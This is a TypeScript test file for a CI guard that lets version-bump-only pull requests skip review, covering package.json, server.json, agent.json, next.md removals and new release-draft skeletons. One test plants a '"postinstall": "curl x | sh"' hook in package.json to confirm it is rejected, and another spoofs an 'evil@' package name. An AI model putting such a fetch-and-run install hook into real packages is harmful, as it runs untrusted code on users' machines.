// REVIEW-EXEMPT · version-bump-only — literal diffs (rule 11): the 0.3.40 dev-bump shape passes; any other line or file does not.
import { expect, test } from 'bun:test';
import { isReleaseDevBumpPrIdentity, loadVersionBumpPolicy, versionBumpOnly } from './pr-land-version-bump.js';

const policy = loadVersionBumpPolicy()!;
const DEV_BUMP = [
  'diff --git a/package.json b/package.json', 'index 1..2 100644', '--- a/package.json', '+++ b/package.json', '@@ -3 +3 @@',
  '-  "version": "0.3.40-dev.0",', '+  "version": "0.4.1-dev.0",',
  'diff --git a/server.json b/server.json', '--- a/server.json', '+++ b/server.json', '@@ -4 +4 @@',
  '-  "version": "0.3.40-dev.0",', '+  "version": "0.4.1-dev.0",', '@@ -12 +12 @@', '-      "version": "0.3.40-dev.0",', '+      "version": "0.4.1-dev.0",',
  'diff --git a/release/next.md b/release/next.md', '--- a/release/next.md', '+++ b/release/next.md', '@@ -5,2 +4,0 @@', '-- shipped line one', '-- shipped line two', '',
].join('\n');

test('policy loads from graphs/policies/review-exempt.yaml', () => {
  expect(policy.versionFiles).toEqual(['package.json', 'server.json', 'integrations/acp-registry/elanous/agent.json']);
  expect(policy.removalOnlyFiles).toEqual(['release/next.md']);
  expect(policy.agentPackageFile).toBe('integrations/acp-registry/elanous/agent.json');
  expect(policy.agentPackageLine!.source).toBe(
    String.raw`^\s*"package"\s*:\s*"elanous@(?:0|[1-9]\d*)\.(?:0|[1-9]\d*)\.(?:0|[1-9]\d*)(?:-(?:0|[1-9]\d*|\d*[A-Za-z-][0-9A-Za-z-]*)(?:\.(?:0|[1-9]\d*|\d*[A-Za-z-][0-9A-Za-z-]*))*)?(?:\+[0-9A-Za-z-]+(?:\.[0-9A-Za-z-]+)*)?"\s*,?\s*$`,
  );
});

// RELEASE-NEXT-MD-CLEAR (0.4.3 12-02): the live dev-bump writes agent.json's
// `"distribution": { "npx": { "package": "elanous@<target>" } }` line, which the
// plain `version_line` regex rejects → the dev-bump identity silently failed →
// the next.md B11 gate killed the landing (main stuck on 0.4.2-dev.0).
test('RELEASE-NEXT-MD-CLEAR: the live dev-bump diff (agent.json npx package line + next.md removals + new draft) is exempt', () => {
  const LIVE_DEV_BUMP = [
    'diff --git a/package.json b/package.json', 'index 1..2 100644', '--- a/package.json', '+++ b/package.json', '@@ -3 +3 @@',
    '-  "version": "0.4.2-dev.0",', '+  "version": "0.4.3-dev.0",',
    'diff --git a/server.json b/server.json', '--- a/server.json', '+++ b/server.json', '@@ -4 +4 @@',
    '-  "version": "0.4.2-dev.0",', '+  "version": "0.4.3-dev.0",', '@@ -12 +12 @@', '-      "version": "0.4.2-dev.0",', '+      "version": "0.4.3-dev.0",',
    'diff --git a/integrations/acp-registry/elanous/agent.json b/integrations/acp-registry/elanous/agent.json',
    '--- a/integrations/acp-registry/elanous/agent.json', '+++ b/integrations/acp-registry/elanous/agent.json', '@@ -4 +4 @@',
    '-  "version": "0.4.2-dev.0",', '+  "version": "0.4.3-dev.0",', '@@ -14 +14 @@',
    '-      "package": "elanous@0.4.2-dev.0",', '+      "package": "elanous@0.4.3-dev.0",',
    'diff --git a/release/next.md b/release/next.md', '--- a/release/next.md', '+++ b/release/next.md', '@@ -5,2 +4,0 @@', '-- shipped line one', '-- shipped line two', '',
    'diff --git a/release/0.4.3-draft.md b/release/0.4.3-draft.md', 'new file mode 100644', 'index 0000000..1111111',
    '--- /dev/null', '+++ b/release/0.4.3-draft.md', '@@ -0,0 +1,11 @@',
    '+# Elanous 0.4.3', '+', '+## What you get', '+', '+## Feat', '+', '+## Fix', '+', '+## Security', '+', '+## Known issues',
  ].join('\n');
  expect(versionBumpOnly(LIVE_DEV_BUMP, policy)).toEqual({
    ok: true,
    files: ['package.json', 'server.json', 'integrations/acp-registry/elanous/agent.json', 'release/next.md', 'release/0.4.3-draft.md'],
  });

  // A non-elanous package target line must stay rejected (spoof guard).
  expect(versionBumpOnly(
    LIVE_DEV_BUMP.replace('+      "package": "elanous@0.4.3-dev.0",', '+      "package": "evil@0.4.3-dev.0",'),
    policy,
  )).toEqual({ ok: false, reason: 'integrations/acp-registry/elanous/agent.json: non-version line' });

  // The npx package line must actually move: re-adding the same removed text (−/+ pair
  // identical) must be rejected by the guard (spoof: bump only "version", keep npx target).
  const unchanged = LIVE_DEV_BUMP.replace(
    '+      "package": "elanous@0.4.3-dev.0",',
    '+      "package": "elanous@0.4.2-dev.0",',
  );
  expect(versionBumpOnly(unchanged, policy)).toEqual({
    ok: false,
    reason: 'integrations/acp-registry/elanous/agent.json: npx package line unchanged',
  });

  // Removing the npx package line entirely (no added line) is also not a bump.
  const removedOnly = LIVE_DEV_BUMP.replace(
    '+      "package": "elanous@0.4.3-dev.0",\n',
    '',
  ).replace(
    '-      "package": "elanous@0.4.2-dev.0",\n',
    '-      "package": "elanous@0.4.3-dev.0",\n',
  );
  expect(versionBumpOnly(removedOnly, policy)).toEqual({
    ok: false,
    reason: 'integrations/acp-registry/elanous/agent.json: npx package line unchanged',
  });
});
test('the dev-bump diff (version lines ⊕ next.md removals) is exempt', () => {
  expect(versionBumpOnly(DEV_BUMP, policy)).toEqual({ ok: true, files: ['package.json', 'server.json', 'release/next.md'] });
});
test('a script line in package.json, a source file, an added next.md line, or no package version → not exempt', () => {
  expect(versionBumpOnly(DEV_BUMP.replace('+  "version": "0.4.1-dev.0",', '+  "version": "0.4.1-dev.0",\n+  "postinstall": "curl x | sh",'), policy))
    .toEqual({ ok: false, reason: 'package.json: non-version line' });
  expect(versionBumpOnly(`${DEV_BUMP}\ndiff --git a/src/a.ts b/src/a.ts\n+x`, policy)).toEqual({ ok: false, reason: 'file src/a.ts is not a version file' });
  expect(versionBumpOnly(DEV_BUMP.replace('-- shipped line two', '+- new claim'), policy)).toEqual({ ok: false, reason: 'release/next.md: added line' });
  expect(versionBumpOnly('diff --git a/server.json b/server.json\n-  "version": "1",\n+  "version": "2",', policy)).toEqual({ ok: false, reason: 'package.json version unchanged' });
});

test('RELEASE-NEXT-MD-CLEAR: brand-new next-version draft skeleton is exempt, while existing draft edits or prose additions are rejected', () => {
  const draftBlock = [
    'diff --git a/release/0.4.6-draft.md b/release/0.4.6-draft.md',
    'new file mode 100644',
    'index 0000000..1111111',
    '--- /dev/null',
    '+++ b/release/0.4.6-draft.md',
    '@@ -0,0 +1,11 @@',
    '+# Elanous 0.4.6',
    '+',
    '+## What you get',
    '+',
    '+## Feat',
    '+',
    '+## Fix',
    '+',
    '+## Security',
    '+',
    '+## Known issues',
  ].join('\n');
  expect(versionBumpOnly(`${DEV_BUMP}\n${draftBlock}`, policy)).toEqual({
    ok: true,
    files: ['package.json', 'server.json', 'release/next.md', 'release/0.4.6-draft.md'],
  });

  // Modifying an existing draft file (not new file / not --- /dev/null) is NOT exempt
  const modifiedExisting = draftBlock.replace('new file mode 100644\n', '').replace('--- /dev/null', '--- a/release/0.4.6-draft.md');
  expect(versionBumpOnly(`${DEV_BUMP}\n${modifiedExisting}`, policy)).toEqual({
    ok: false,
    reason: 'release/0.4.6-draft.md: existing draft modified',
  });

  // Adding non-skeleton prose/bullet into a new draft is NOT exempt
  expect(versionBumpOnly(`${DEV_BUMP}\n${draftBlock}\n+- unreviewed release claim`, policy)).toEqual({
    ok: false,
    reason: 'release/0.4.6-draft.md: non-skeleton draft line',
  });

  // Non-draft filename under release/ is NOT exempt
  expect(versionBumpOnly(`${DEV_BUMP}\ndiff --git a/release/notes.md b/release/notes.md\nnew file mode 100644\n--- /dev/null\n+++ b/release/notes.md\n+## Feat`, policy)).toEqual({
    ok: false,
    reason: 'file release/notes.md is not a version file',
  });
});

test('RELEASE-DEVBUMP-NEXTMD-CHECK-FU: policy ledger grants deletion-dominant and next.md B11 exemptions only to release-pipeline version-dev-bump PR identity', () => {
  expect(policy.landExemptions).toEqual({
    deletionDominantFiles: ['release/next.md'],
    skipNextMdB11: true,
  });

  // Reproduce a901a630: release/next.md clears 15 shipped bullets (+0/-15) on version-dev-bump branch/title.
  const removedLines = Array.from({ length: 15 }, (_, i) => `-- shipped entry ${i + 1}`); // 출처: #39519 a901a630 +0/-15 reproduction
  const a901a630Diff = [
    'diff --git a/package.json b/package.json',
    '--- a/package.json',
    '+++ b/package.json',
    '@@ -3 +3 @@',
    '-  "version": "0.4.5",',
    '+  "version": "0.4.6-dev.0",',
    'diff --git a/release/next.md b/release/next.md',
    '--- a/release/next.md',
    '+++ b/release/next.md',
    '@@ -5,15 +4,0 @@',
    ...removedLines,
  ].join('\n');

  expect(isReleaseDevBumpPrIdentity({
    diff: a901a630Diff,
    branch: 'release-version-dev-bump-1763790000000-4242',
    title: 'version: 0.4.6-dev.0',
  }, policy)).toEqual({
    ok: true,
    files: ['package.json', 'release/next.md'],
    exemptDeletionDominantFiles: ['release/next.md'],
    skipNextMdB11: true,
  });

  // Ordinary feature branch / non-dev-bump title is NOT exempt even with identical diff
  expect(isReleaseDevBumpPrIdentity({
    diff: a901a630Diff,
    branch: 'feat/clear-notes',
    title: 'chore: clear notes',
  }, policy).ok).toBe(false);

  // Release-pipeline branch that adds a line to release/next.md is NOT exempt
  expect(isReleaseDevBumpPrIdentity({
    diff: `${a901a630Diff}\n+- newly added claim`,
    branch: 'release-version-dev-bump-1763790000000-4242',
    title: 'version: 0.4.6-dev.0',
  }, policy)).toEqual({
    ok: false,
    reason: 'release/next.md: added line',
  });
});
